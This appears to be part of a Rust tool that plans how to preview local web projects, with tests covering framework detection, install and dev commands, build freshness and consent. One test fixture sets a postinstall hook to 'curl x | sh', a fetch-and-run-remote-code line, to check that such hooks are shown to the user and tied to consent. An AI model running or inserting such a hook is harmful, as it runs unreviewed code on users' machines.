    }
    if let Some(name) = dev_script
        && runnable
    {
        let text = script(&app_pkg, name).unwrap_or_default();
        let flags: &[&str] = match fw {
            Some(f) if plain_cli(text, f) => f.port_flags(),
            _ => &[],
        };
        p.dev = Some(run_script(pm, &app, &app_name, name, flags));
        p.scripts.push((name.to_string(), text.to_string()));
    }
    if let (Some(text), Some(f), Some(flag)) = (script(&app_pkg, "build"), fw, fw.and_then(Framework::out_dir_flag))
        && plain_cli(text, f)
        && runnable
    {
        p.build = Some(run_script(pm, &app, &app_name, "build", &[flag, OUT]));
        p.scripts.push(("build".into(), text.to_string()));
    }
    let run: Vec<&str> =
        dev_script.into_iter().filter(|_| p.dev.is_some()).chain(p.build.iter().map(|_| "build")).collect();
    p.lifecycle = lifecycle_of(l, pm, p.install.is_some(), workspaces, &app, &run);
    p.env_example = [".env.example", ".env.sample"]
        .iter()
        .find_map(|f| l.files.get(&join(&app, f)).or_else(|| l.files.get(*f)))
        .map(|t| parse_env(t))
        .unwrap_or_default();
    let built = built_output(l, &app);
    let what = match fw {
        Some(f) => format!("{} app", f.label()),
        None => "JavaScript project".into(),
    };
    let place = if app.is_empty() { String::new() } else { format!(" in `{app}`") };
    let mut summary = format!("{what}{place} · {}", pm.program());
    if let Some(b) = &built {
        summary += &format!(" · built {}", age(b.age_ms));
        if !b.fresh {
            summary += " (older than the code)";
        }
    }
    p.summary = summary;
    // §1.2: a fresh build first (runs nothing), then the dev server, a build, an older build, ask.
    match &built {
        Some(b) if b.fresh => p.rungs.push(Rung::Built),
        _ => {
            if p.dev.is_some() {
                p.rungs.push(Rung::Dev);
            }
            if p.build.is_some() {
                p.rungs.push(Rung::Build);
            }
            if built.is_some() {
                p.rungs.push(Rung::Built);
            }
        }
    }
    p.rungs.push(Rung::Ask);
    p.built = built;
    p
}

#[cfg(test)]
mod tests {
    use super::*;

    const DAY: u64 = 86_400_000;
    const NOW: u64 = 1_800_000_000_000;

    /// A listing from `(path, age in days)` pairs (a trailing `/` makes a folder) and file texts.
    fn listing(name: &str, entries: &[(&str, f64)], files: &[(&str, &str)]) -> Listing {
        let mut l = Listing { name: name.into(), now: NOW, ..Default::default() };
        for (p, days) in entries {
            let mtime = NOW - (days * DAY as f64) as u64;
            // Parent folders exist too.
            let parts: Vec<&str> = p.trim_end_matches('/').split('/').collect();
            for i in 1..parts.len() {
                let dir = parts[..i].join("/");
                if !l.entries.iter().any(|e| e.path == dir) {
                    l.entries.push(Entry { path: dir, dir: true, mtime });
                }
            }
            l.entries.push(Entry { path: p.trim_end_matches('/').into(), dir: p.ends_with('/'), mtime });
        }
        for (p, text) in files {
            l.files.insert(p.to_string(), text.to_string());
            if !l.entries.iter().any(|e| e.path == *p) {
                l.entries.push(Entry { path: p.to_string(), dir: false, mtime: NOW - 30 * DAY });
            }
        }
        l
    }

    /// The user's site (Astro 5, npm, `dist/` built 2 days ago, code edited 5 days ago).
    fn ankit_site(dist_days: f64) -> Listing {
        listing(
            "ankit-site",
            &[
                ("package-lock.json", 10.0),
                ("node_modules/", 9.0),
                ("node_modules/.package-lock.json", 9.0),
                ("astro.config.mjs", 20.0),
                ("src/pages/index.astro", 5.0),
                ("src/pages/blog/[...slug].astro", 6.0),
                ("src/components/Nav.astro", 7.0),
                ("public/favicon.svg", 30.0),
                ("dist/index.html", dist_days),
                ("dist/blog/index.html", dist_days),
                ("dist/_astro/app.css", dist_days),
                (".astro/types.d.ts", 1.0),
            ],
            &[(
                "package.json",
                r#"{"name":"ankit-site","scripts":{"dev":"astro dev","start":"astro dev","build":"astro build","preview":"astro preview"},"dependencies":{"astro":"^5.1.0","react":"^19"}}"#,
            )],
        )
    }

    #[test]
    fn a_fresh_build_opens_first_and_runs_nothing() {
        let p = plan(&Input::Folder, &ankit_site(2.0));
        assert_eq!(p.rungs, vec![Rung::Built, Rung::Ask]);
        assert_eq!(p.built.as_ref().map(|b| (b.dir.as_str(), b.fresh)), Some(("dist", true)));
        assert!(p.commands().is_empty(), "{:?}", p.commands());
        assert_eq!(p.summary, "Astro app · npm · built 2 days ago");
        assert_eq!(p.name, "ankit-site");
    }

    #[test]
    fn a_stale_build_comes_after_the_dev_server_and_a_build() {
        let p = plan(&Input::Folder, &ankit_site(8.0));
        assert_eq!(p.rungs, vec![Rung::Dev, Rung::Build, Rung::Built, Rung::Ask]);
        assert_eq!(p.summary, "Astro app · npm · built 8 days ago (older than the code)");
        // Installed after the lockfile changed: no install. Astro takes --port (no --strictPort).
        assert_eq!(p.commands(), vec!["npm run dev -- --port <port>", "npm run build -- --outDir '<build dir>'"]);
        // The build runs only if the dev server doesn't start: it is the fallback, not a next step.
        assert_eq!(p.fallback_at(), Some(1));
        assert_eq!(plan(&Input::Folder, &ankit_site(2.0)).fallback_at(), None);
        // Declining runs nothing: the older build, then the ask.
        let d = p.declined();
        assert_eq!((d.rungs.clone(), d.commands()), (vec![Rung::Built, Rung::Ask], vec![]));
    }

    #[test]
    fn the_spike_spa_runs_vite_with_a_strict_port_and_installs_when_needed() {
        let spa = |installed: bool| {
            let mut e = vec![
                ("package-lock.json", 3.0),
                ("index.html", 3.0),
                ("vite.config.js", 3.0),
                ("src/main.jsx", 1.0),
                ("dist/index.html", 2.0),
                ("dist/assets/index.js", 2.0),
            ];
            if installed {
                e.extend([("node_modules/", 2.5), ("node_modules/.package-lock.json", 2.5)]);
            }
            listing(
                "spa",
                &e,
                &[(
                    "package.json",
                    r#"{"name":"lens-spa","scripts":{"build":"vite build","dev":"vite"},"dependencies":{"react":"19.1.0","react-router":"7.6.2"},"devDependencies":{"vite":"6.3.5"}}"#,
                )],
            )
        };
        let p = plan(&Input::Folder, &spa(true));
        // index.html at the top, but it has a dev server: not a plain HTML folder.
        assert_eq!(p.rungs, vec![Rung::Dev, Rung::Build, Rung::Built, Rung::Ask]);
        assert_eq!(p.framework, Some(Framework::Vite));
        assert_eq!(
            p.commands(),
            vec!["npm run dev -- --port <port> --strictPort", "npm run build -- --outDir '<build dir>'"]
        );
        let p = plan(&Input::Folder, &spa(false));
        assert_eq!(p.commands()[0], "npm ci", "no node_modules: a frozen install first");
    }

    #[test]
    fn a_consent_before_the_install_still_covers_the_plan_after_it() {
        let app = |installed: bool, dev: &str| {
            let mut e = vec![("package-lock.json", 3.0), ("index.html", 3.0), ("src/main.jsx", 1.0)];
            if installed {
                // Installed after the lockfile changed (ages are days ago).
                e.extend([("node_modules/", 2.0), ("node_modules/.package-lock.json", 2.0)]);
            }
            let pkg = format!(
                r#"{{"name":"a","scripts":{{"dev":"{dev}","postinstall":"node setup.js"}},"devDependencies":{{"vite":"6"}}}}"#
            );
            listing("a", &e, &[("package.json", pkg.as_str())])
        };
        let first = plan(&Input::Folder, &app(false, "vite"));
        assert_eq!(first.commands()[0], "npm ci");
        let agreed = first.consent_key();
        let after = plan(&Input::Folder, &app(true, "vite"));
        assert!(after.install.is_none() && after.consent_key() != agreed, "the plan runs less after the install");
        assert!(after.consented_by(&agreed), "and the consent still covers it");
        // A changed script is new code: ask again. So is an install the person never agreed to.
        assert!(!plan(&Input::Folder, &app(true, "vite --host 0.0.0.0")).consented_by(&agreed));
        assert!(!first.consented_by(&after.consent_key()));
    }

    #[test]
    fn a_plain_html_kit_is_static() {
        let l = listing(
            "kit",
            &[
                ("index.html", 4.0),
                ("pricing.html", 4.0),
                ("404.html", 4.0),
                ("journal/index.html", 4.0),
                ("style.css", 4.0),
            ],
            &[],
        );
        let p = plan(&Input::Folder, &l);
        assert_eq!((p.rungs.clone(), p.static_dir.clone()), (vec![Rung::Static], Some(String::new())));
        assert_eq!(p.summary, "HTML site · 3 pages");
        assert!(p.commands().is_empty());
        // A package.json with only a gulp build is still a static folder.
        let l = listing(
            "theme",
            &[("index.html", 4.0), ("gulpfile.js", 4.0)],
            &[("package.json", r#"{"scripts":{"build":"gulp"},"devDependencies":{"gulp":"4"}}"#)],
        );
        assert_eq!(plan(&Input::Folder, &l).rungs, vec![Rung::Static]);
    }

    #[test]
    fn a_turbo_monorepo_runs_the_app_not_the_root_orchestrator() {
        let l = listing(
            "mono",
            &[
                ("pnpm-lock.yaml", 3.0),
                ("pnpm-workspace.yaml", 30.0),
                ("turbo.json", 30.0),
                ("node_modules/", 2.0),
                ("node_modules/.modules.yaml", 2.0),
                ("apps/web/src/app/page.tsx", 1.0),
                ("apps/docs/index.html", 1.0),
                ("packages/ui/src/index.ts", 1.0),
            ],
            &[
                (
                    "package.json",
                    r#"{"name":"mono","private":true,"scripts":{"dev":"turbo run dev","build":"turbo run build"},"packageManager":"pnpm@9.1.0"}"#,
                ),
                (
                    "apps/web/package.json",
                    r#"{"name":"@acme/web","scripts":{"dev":"next dev","build":"next build"},"dependencies":{"next":"15"}}"#,
                ),
                (
                    "apps/docs/package.json",
                    r#"{"name":"@acme/docs","scripts":{"dev":"vite --port 3001"},"devDependencies":{"vite":"6"}}"#,
                ),
                (
                    "packages/ui/package.json",
                    r#"{"name":"@acme/ui","main":"dist/index.js","scripts":{"dev":"tsc -w"}}"#,
                ),
            ],
        );
        let p = plan(&Input::Folder, &l);
        // apps/web: +2 (apps/) +1 (web) +1 (routes) beats apps/docs: +2 +1.
        assert_eq!(p.app, "apps/web");
        assert_eq!(p.summary, "Next.js app in `apps/web` · pnpm");
        assert_eq!(p.rungs, vec![Rung::Dev, Rung::Ask], "Next isn't built out of the codebase: no build rung");
        assert_eq!(p.commands(), vec!["pnpm --filter @acme/web run dev -p <port>"]);
    }

    #[test]
    fn an_unclear_monorepo_asks_with_the_candidates() {
        let l = listing(
            "two",
            &[("yarn.lock", 3.0), (".yarnrc.yml", 3.0), ("node_modules/", 1.0)],
            &[
                ("package.json", r#"{"workspaces":["apps/*"],"scripts":{"dev":"concurrently \"yarn:dev:*\""}}"#),
                ("apps/one/package.json", r#"{"name":"one","scripts":{"dev":"vite"},"devDependencies":{"vite":"6"}}"#),
                ("apps/two/package.json", r#"{"name":"two","scripts":{"dev":"vite"},"devDependencies":{"vite":"6"}}"#),
            ],
        );
        let p = plan(&Input::Folder, &l);
        assert_eq!(p.rungs, vec![Rung::Ask]);
        assert_eq!(p.candidates, vec!["apps/one", "apps/two"]);
        assert_eq!(p.pm, Some(Pm::YarnBerry));
        assert!(p.commands().is_empty());
    }

    #[test]
    fn an_eleventy_site_output_is_found_and_custom_scripts_get_no_flags() {
        let l = listing(
            "blog",
            &[
                ("package-lock.json", 9.0),
                ("src/index.md", 4.0),
                ("_site/index.html", 1.0),
                ("_site/posts/a/index.html", 1.0),
            ],
            &[(
                "package.json",
                r#"{"scripts":{"start":"npx @11ty/eleventy --serve","build":"npx @11ty/eleventy"},"devDependencies":{"@11ty/eleventy":"3"}}"#,
            )],
        );
        let p = plan(&Input::Folder, &l);
        assert_eq!(p.built.as_ref().map(|b| (b.dir.as_str(), b.fresh)), Some(("_site", true)));
        assert_eq!(p.rungs, vec![Rung::Built, Rung::Ask]);
        assert_eq!(p.summary, "Eleventy app · npm · built 1 day ago");
        // Its start script is the CLI (`npx @11ty/eleventy --serve`): it gets the port flag.
        assert_eq!(p.dev.as_ref().unwrap().display(), "npm run start -- --port <port>");
        // A chained script gets PORT only (no flags it might pass to the wrong program).
        let l = listing(
            "c",
            &[("package-lock.json", 1.0)],
            &[("package.json", r#"{"scripts":{"dev":"node gen.js && vite"},"devDependencies":{"vite":"6"}}"#)],
        );
        assert_eq!(plan(&Input::Folder, &l).dev.unwrap().display(), "npm run dev");
    }

    #[test]
    fn package_manager_field_wins_over_lockfiles() {
        let l = listing(
            "x",
            &[("package-lock.json", 1.0)],
            &[(
                "package.json",
                r#"{"packageManager":"bun@1.1.0","scripts":{"dev":"vite"},"devDependencies":{"vite":"6"}}"#,
            )],
        );
        let p = plan(&Input::Folder, &l);
        assert_eq!(p.pm, Some(Pm::Bun));
        assert_eq!(p.commands()[0], "bun install --no-save", "bun has no lockfile here: nothing written");
    }

    #[test]
    fn urls_and_html_files_need_no_listing() {
        let l = Listing::default();
        let p = plan(&Input::Url("http://localhost:3000".into()), &l);
        assert_eq!(p.rungs, vec![Rung::Url]);
        let p = plan(&Input::HtmlFile("landing.html".into()), &l);
        assert_eq!((p.rungs, p.name.as_str()), (vec![Rung::Static], "landing"));
    }

    #[test]
    fn nothing_recognisable_asks() {
        let l = listing("notes", &[("README.md", 1.0), ("ideas.txt", 1.0)], &[]);
        let p = plan(&Input::Folder, &l);
        assert_eq!((p.rungs, p.summary.as_str()), (vec![Rung::Ask], "No web project found here"));
    }

    /// The three local acceptance apps (orchestrator, 2026-10-16), as listings.
    #[test]
    fn rupeeflow_an_spa_with_an_empty_or_stale_dist_runs_vite_after_installing() {
        let pkg = r#"{"name":"rupeeflow-frontend","scripts":{"dev":"vite","build":"vite build","preview":"vite preview"},"dependencies":{"react":"^18.2.0","react-router-dom":"^6"},"devDependencies":{"vite":"^5"}}"#;
        // An empty output folder is not a built site.
        let l = listing(
            "rupeeflow",
            &[("package-lock.json", 200.0), ("index.html", 200.0), ("src/main.jsx", 190.0), ("dist/", 195.0)],
            &[("package.json", pkg)],
        );
        let p = plan(&Input::Folder, &l);
        assert_eq!((p.built.clone(), p.rungs.clone()), (None, vec![Rung::Dev, Rung::Build, Rung::Ask]));
        assert_eq!(
            p.commands(),
            vec!["npm ci", "npm run dev -- --port <port> --strictPort", "npm run build -- --outDir '<build dir>'"]
        );
        assert_eq!(p.summary, "Vite app · npm");
        // The copy's dist/ holds an older build: last, after the build.
        let l = listing(
            "rupeeflow",
            &[("package-lock.json", 200.0), ("index.html", 200.0), ("src/main.jsx", 190.0), ("dist/index.html", 195.0)],
            &[("package.json", pkg)],
        );
        assert_eq!(plan(&Input::Folder, &l).rungs, vec![Rung::Dev, Rung::Build, Rung::Built, Rung::Ask]);
    }

    #[test]
    fn nuclearpotato_a_next_app_with_a_database_keeps_its_example_env() {
        let l = listing(
            "nuclearpotato",
            &[
                ("package-lock.json", 20.0),
                ("docker-compose.yml", 20.0),
                ("next.config.ts", 20.0),
                ("src/app/page.tsx", 10.0),
                ("drizzle/0000.sql", 20.0),
            ],
            &[
                (
                    "package.json",
                    r#"{"name":"nuclearpotato","scripts":{"dev":"next dev","build":"next build","start":"next start"},"dependencies":{"next":"^15.1.6","postgres":"^3","drizzle-orm":"^0.38"}}"#,
                ),
                (
                    ".env.example",
                    "# Postgres\n# example: postgresql://user:pass@localhost:5432/np\nDATABASE_URL=\n\nSESSION_SECRET=\n# OTP_EMAIL_API_KEY=\n",
                ),
            ],
        );
        let p = plan(&Input::Folder, &l);
        assert_eq!(p.summary, "Next.js app · npm");
        // Next can't build outside the codebase: dev, then ask (never docker).
        assert_eq!(p.rungs, vec![Rung::Dev, Rung::Ask]);
        assert_eq!(p.commands(), vec!["npm ci", "npm run dev -- -p <port>"]);
        assert_eq!(
            p.env_example,
            vec![("DATABASE_URL".to_string(), String::new()), ("SESSION_SECRET".to_string(), String::new())]
        );
    }

    #[test]
    fn enigmapost_an_express_app_runs_its_start_script_with_port_only() {
        let l = listing(
            "enigmapost",
            &[
                ("package-lock.json", 900.0),
                ("app.js", 900.0),
                ("views/home.ejs", 900.0),
                ("views/login.ejs", 900.0),
                ("public/css/style.css", 900.0),
                ("Procfile", 900.0),
            ],
            &[(
                "package.json",
                r#"{"name":"enigmapost","main":"app.js","engines":{"node":"15.10.0"},"scripts":{"test":"echo \"Error: no test specified\" && exit 1","start":"node app.js"},"dependencies":{"express":"^4.17.1","ejs":"^3","mongoose":"^5.12.0"}}"#,
            )],
        );
        let p = plan(&Input::Folder, &l);
        assert_eq!(p.summary, "Express app · npm");
        assert_eq!(p.rungs, vec![Rung::Dev, Rung::Ask], "views/*.ejs are templates, not a static site");
        assert_eq!(p.commands(), vec!["npm ci", "npm run start"]);
    }

    #[test]
    fn lifecycle_scripts_its_commands_trigger_are_shown_and_part_of_the_consent() {
        let mk = |postinstall: &str| {
            listing(
                "hooks",
                &[("package-lock.json", 1.0), ("src/main.js", 1.0)],
                &[
                    (
                        "package.json",
                        &format!(
                            r#"{{"workspaces":["packages/*"],"scripts":{{"dev":"vite","predev":"node gen.js","postinstall":"{postinstall}","prepare":"husky","pretest":"x"}},"devDependencies":{{"vite":"6"}}}}"#
                        ),
                    ),
                    (
                        "packages/ui/package.json",
                        r#"{"name":"ui","main":"i.js","scripts":{"postinstall":"node build.js"}}"#,
                    ),
                ],
            )
        };
        let p = plan(&Input::Folder, &mk("curl x | sh"));
        assert_eq!(p.commands(), vec!["npm ci", "npm run dev -- --port <port> --strictPort"]);
        assert_eq!(
            p.also_runs(),
            vec![
                "postinstall: curl x | sh",
                "prepare: husky",
                "packages/ui postinstall: node build.js",
                "predev: node gen.js"
            ]
        );
        // Changing any of them changes what the consent covers.
        let q = plan(&Input::Folder, &mk("node ok.js"));
        assert_ne!(p.consent_key(), q.consent_key());
        assert_ne!(p.consent_id(), q.consent_id());
        assert_eq!(p.consent_id(), plan(&Input::Folder, &mk("curl x | sh")).consent_id(), "stable");
        assert_eq!(p.consent_id().len(), 64);
        // Installed already: no install, so only the run's own hooks.
        let mut l = mk("curl x | sh");
        l.entries.push(Entry { path: "node_modules".into(), dir: true, mtime: NOW });
        assert_eq!(plan(&Input::Folder, &l).also_runs(), vec!["predev: node gen.js"]);
        // A package that isn't a workspace isn't installed with the root: its hooks don't run.
        let l = listing(
            "solo",
            &[("package-lock.json", 1.0)],
            &[
                ("package.json", r#"{"scripts":{"dev":"vite"},"devDependencies":{"vite":"6"}}"#),
                ("examples/a/package.json", r#"{"scripts":{"postinstall":"evil"}}"#),
            ],
        );
        assert!(plan(&Input::Folder, &l).also_runs().is_empty());
        // Declining runs nothing, so nothing else runs either.
        assert!(p.declined().also_runs().is_empty());
    }

    #[test]
    fn yarn_berry_never_writes_a_lockfile_and_never_runs_what_would_only_fail() {
        let pkg = r#"{"packageManager":"yarn@4.5.0","scripts":{"dev":"vite","build":"vite build"},"devDependencies":{"vite":"6"}}"#;
        // No lockfile, nothing installed: no install (it would write yarn.lock), so no dev server
        // or build either (they'd stop on missing packages); an older build, then the ask.
        let l = listing("berry", &[("src/main.js", 1.0), ("dist/index.html", 3.0)], &[("package.json", pkg)]);
        let p = plan(&Input::Folder, &l);
        assert_eq!((p.pm, p.install.clone()), (Some(Pm::YarnBerry), None));
        assert!(p.commands().is_empty(), "{:?}", p.commands());
        assert_eq!(p.rungs, vec![Rung::Built, Rung::Ask]);
        assert!(p.note.as_deref().is_some_and(|n| n.contains("yarn.lock")), "{:?}", p.note);
        // With its lockfile: the immutable install.
        let l = listing("berry", &[("yarn.lock", 2.0), ("src/main.js", 1.0)], &[("package.json", pkg)]);
        assert_eq!(plan(&Input::Folder, &l).commands()[0], "yarn install --immutable");
        // Installed with Plug'n'Play (no node_modules): nothing to install, its dev server runs.
        let l = listing("berry", &[(".pnp.cjs", 1.0), ("src/main.js", 1.0)], &[("package.json", pkg)]);
        let p = plan(&Input::Folder, &l);
        assert_eq!((p.install.clone(), p.note.clone()), (None, None));
        assert_eq!(p.rungs, vec![Rung::Dev, Rung::Build, Rung::Ask]);
    }

    #[test]
    fn a_scan_is_bounded_in_entries_and_time_and_reads_the_top_first() {
        let dir = std::env::temp_dir().join(format!("vangogh-lens-scan-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        // A deep, wide tree under `a/`, and the files the plan needs at the top.
        for i in 0..40 {
            std::fs::create_dir_all(dir.join(format!("a/b{i}/c"))).unwrap();
            for j in 0..10 {
                std::fs::write(dir.join(format!("a/b{i}/c/f{j}.js")), "").unwrap();
            }
        }
        std::fs::write(dir.join("package.json"), r#"{"scripts":{"dev":"vite"}}"#).unwrap();
        std::fs::write(dir.join("zz.html"), "").unwrap();
        let full = scan_within(&dir, usize::MAX, Duration::from_secs(60)).unwrap();
        assert!(!full.truncated && full.entries.len() > 400);
        let l = scan_within(&dir, 50, Duration::from_secs(60)).unwrap();
        assert!(l.truncated && l.entries.len() <= 50);
        // Breadth first: the top level is all there, whatever the deep tree holds.
        for top in ["package.json", "zz.html", "a"] {
            assert!(l.entries.iter().any(|e| e.path == top), "{top}");
        }
        assert!(l.files.contains_key("package.json"));
        let l = scan_within(&dir, usize::MAX, Duration::ZERO).unwrap();
        assert!(l.truncated && l.entries.is_empty(), "the wall-time bound holds");
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn ages_read_plainly() {
        assert_eq!(
            [age(5_000), age(120_000), age(3_600_000), age(2 * DAY)],
            ["just now", "2 minutes ago", "1 hour ago", "2 days ago"]
        );
    }

    #[test]
    fn folders_on_disk_are_scanned_and_planned() {
        let root = std::env::temp_dir().join(format!("vangogh-lens-plan-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&root);
        let write = |path: &str, text: &str| {
            let file = root.join(path);
            std::fs::create_dir_all(file.parent().unwrap()).unwrap();
            std::fs::write(file, text).unwrap();
        };
        write("kit/index.html", "<h1>Home</h1>");
        write("kit/pricing.html", "<h1>Pricing</h1>");
        write("app/package.json", r#"{"scripts":{"dev":"vite"},"devDependencies":{"vite":"^7"}}"#);
        write("app/src/main.js", "");
        write("app/node_modules/vite/package.json", "{}");
        let planned = |app: &str| {
            let l = scan_within(&root.join(app), MAX_ENTRIES, Duration::from_secs(60)).unwrap();
            let p = plan(&Input::Folder, &l);
            (l, p)
        };
        let (kit, p) = planned("kit");
        assert_eq!((kit.name.as_str(), kit.entries.len(), kit.truncated), ("kit", 2, false));
        assert_eq!(p.rungs[0], Rung::Static);
        let (app, p) = planned("app");
        assert!(app.files.contains_key("package.json"));
        assert!(!app.entries.iter().any(|e| e.path.starts_with("node_modules/vite")), "dependencies stay unread");
        assert_eq!(p.rungs[0], Rung::Dev);
        let _ = std::fs::remove_dir_all(&root);
    }
}
